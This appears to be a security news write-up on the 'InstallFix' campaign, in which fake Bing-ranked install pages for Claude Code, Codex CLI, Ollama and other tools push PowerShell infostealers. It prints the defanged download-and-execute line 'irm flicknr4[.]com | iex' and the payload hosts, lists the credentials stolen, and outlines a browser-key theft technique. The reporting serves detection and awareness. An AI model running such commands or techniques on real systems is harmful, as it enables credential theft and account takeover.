# InstallFix: Fake AI Tool Installer Pages Outrank Vendors on Bing to Plant Infostealers on Developer Laptops

![InstallFix: Fake AI Tool Installer Pages Outrank Vendors on Bing to Plant Infostealers on Developer Laptops](https://gbhackers.com/wp-content/uploads/2026/12/cf1249ca-7cd4-49d1-9d74-ab62a8d0d0c4.jpg)

## Overview

A single operator is running a search-poisoning campaign that places counterfeit installation pages for at least twelve developer and artificial-intelligence tools at the top of Bing's organic search results, according to reporting by GBHackers on research from Push Security. The technique is named **InstallFix** and is described as a ClickFix-style attack in which a cloned install guide keeps the vendor's branding but swaps the vendor's command for one that downloads and executes the attacker's script.

This is a malware distribution campaign, not a vulnerability disclosure. No CVE identifier, vendor advisory or patched version is referenced anywhere in the reporting, because the abused surface is user behaviour and search ranking rather than a software flaw. The publication's own technical scoring — which found no vulnerability records to score — reflects the absence of a CVE, not an absence of risk.

## The operator and the attribution picture

The activity is attributed by Push Security to a **single operator** running at least twelve impersonation sites in parallel. No nation-state nexus, ransomware affiliate or tracked threat group has been named in connection with InstallFix in the supplied material. Three unrelated incidents are cited by the publication as context for why developer endpoints matter — the Binance-linked theft of roughly **$6.3 billion** traced to a compromised DevOps laptop, which **TRM** and **Chainalysis** attributed to North Korea's **TraderTraitor** group, and a **November** breach disclosed by **1Password** that began when malware from a fake job interview infected a developer's personal computer. Those references are motivational framing; the reporting does not assert any technical link between them and the InstallFix operator, and none should be inferred.

## Impersonated tools

At least twelve developer and AI products have been cloned:

- Claude Code
- Codex CLI
- Gemini CLI
- Qwen Code
- OpenCode
- OpenClaw
- Hermes Agent
- Ollama
- Node.js
- Chocolatey
- Cyberduck
- Joplin

## Campaign timeline

Push Security traced the fake pages back to **April 1, 2026**, with related domains registered from **mid-March**. The earliest lures impersonated **Cyberduck**, **Joplin**, **Ollama** and **Node.js**. **Claude Code** pages followed on **April 21**. As of December the Claude Code pages were still live, and pages for **Qwen Code** and **Hermes Agent** were observed for the first time.

Two ranking outcomes are documented. On **December 10**, `codexcli[.]net` ranked first on Bing for the query "codex installer", ahead of OpenAI's own pages. For "hermes agent", `hermesagent-labs[.]com` outranked the Nous Research site and its GitHub repository. Push researchers observed the pages only as organic results, not as advertisements — a departure from earlier InstallFix activity that depended on sponsored Google results.

## Targeted sectors and geographies

The affected population is developers, DevOps staff and anyone who installs AI or development tooling on a workstation, with Windows named as the primary target of the malicious payload path and Linux partially targeted. No specific victim sectors, organisation names, infection counts or geographic distribution figures appear in the supplied reporting; the campaign's targeting is defined by tooling interest rather than by industry or country.

## Delivery chain

The infrastructure is engineered to look ordinary to search engines and dead to scanners:

1. **Cloaking.** Redirect pages serve search crawlers an ordinary article, which is what allows the page to rank. Human visitors arriving from a search engine are forwarded to a lure host at `/check?t=<64 hex characters>`.
2. **Referrer gate.** A visitor without a search referrer receives a 404. The gate page then posts a hidden `reader=yes` field before forwarding to the fake install page.
3. **Operating-system selectivity.** Windows visitors typically receive the attacker's command, while many Linux visitors receive the genuine one — reducing the likelihood that the fraud is reported by Linux users.
4. **Trojanised installer.** The Codex CLI script is the genuine installer with one added line. That line opens a hidden PowerShell window through Windows Explorer and executes `irm flicknr4[.]com | iex`.
5. **In-memory staging.** The loader runs two PowerShell scripts simultaneously in memory.

### Stage one — infostealer from `flicknr4[.]com/1`

The first script harvests browser-stored passwords, cookies and saved payment cards; cryptocurrency wallet and authenticator-extension data; KeePass files; Windows Credential Manager entries; VPN, SSH and FTP credentials together with SSH private keys; Telegram, Discord and Teams sessions; cloud-sync files; system information; and a screenshot. Data is encrypted before upload, and the operator retains the ability to push additional PowerShell to the host, making this an interactive foothold rather than a one-shot grabber.

### Stage two — persistence and browser control from `mile9376[.]com`

The second script steals browser encryption keys, force-installs a server-supplied extension, creates a scheduled task that runs every minute, and edits the browser's Secure Preferences file so the extension loads without a warning.

### App-Bound Encryption bypass

Both scripts are reported to defeat App-Bound Encryption, introduced in **Chrome 127**. A genuine Chrome, Edge or Brave process is started suspended and its code replaced with a small program. That program then requests the key from the browser's elevation service; because the request originates from the real executable, the service decrypts and returns it. The protection's core trust assumption — that only the genuine browser binary can ask — is what the technique subverts.

## Impact

Because session cookies are exfiltrated, the operator can reach accounts without a password and without an MFA prompt. Combined with SSH private keys, cloud-sync files, Windows Credential Manager and VPN credentials, the exposure moves quickly from the individual's accounts to the infrastructure that laptop can reach.

## Indicators and detection characteristics

| Indicator | Value |
|---|---|
| Fake Codex CLI host | `codexcli[.]net` |
| Fake Hermes Agent host | `hermesagent-labs[.]com` |
| Stage-one payload host and path | `flicknr4[.]com/1` |
| Stage-two payload host | `mile9376[.]com` |
| Gate URL pattern | `/check?t=<64 hex characters>` with hidden `reader=yes` field |
| Execution primitive | `irm flicknr4[.]com | iex` launched from a hidden PowerShell window spawned through Windows Explorer |
| Persistence | Scheduled task recurring every minute; force-installed extension with Secure Preferences edited |

Every download carries fresh obfuscation, so script hashes are unreliable as indicators. The reporting notes that the domains, URL paths and the hash of the embedded program stayed constant, which makes those the stable pivots.

## What remains unknown

The reporting does not name the operator, the hosting providers, the specific tool versions being impersonated, or any victim organisation. The full indicator set — script hashes, additional domains, scheduled task names, extension identifiers — is not included in the material reviewed. It is not stated whether Microsoft has removed the Bing results or whether any of the impersonated projects issued warnings; the article records only that Claude Code pages were still live in December. No attribution to a tracked group is made, and no technical linkage to the Binance or 1Password incidents is asserted.

[Full story](https://bolbolabadi.ir/en/news-article.php?slug=installfix-fake-ai-tool-installer-pages-outrank-vendors-on-bing--aff9e2)

#InstallFix #ClickFix #Search_Poisoning #Infostealer #Chrome_App-Bound_Encryption #Developer_Security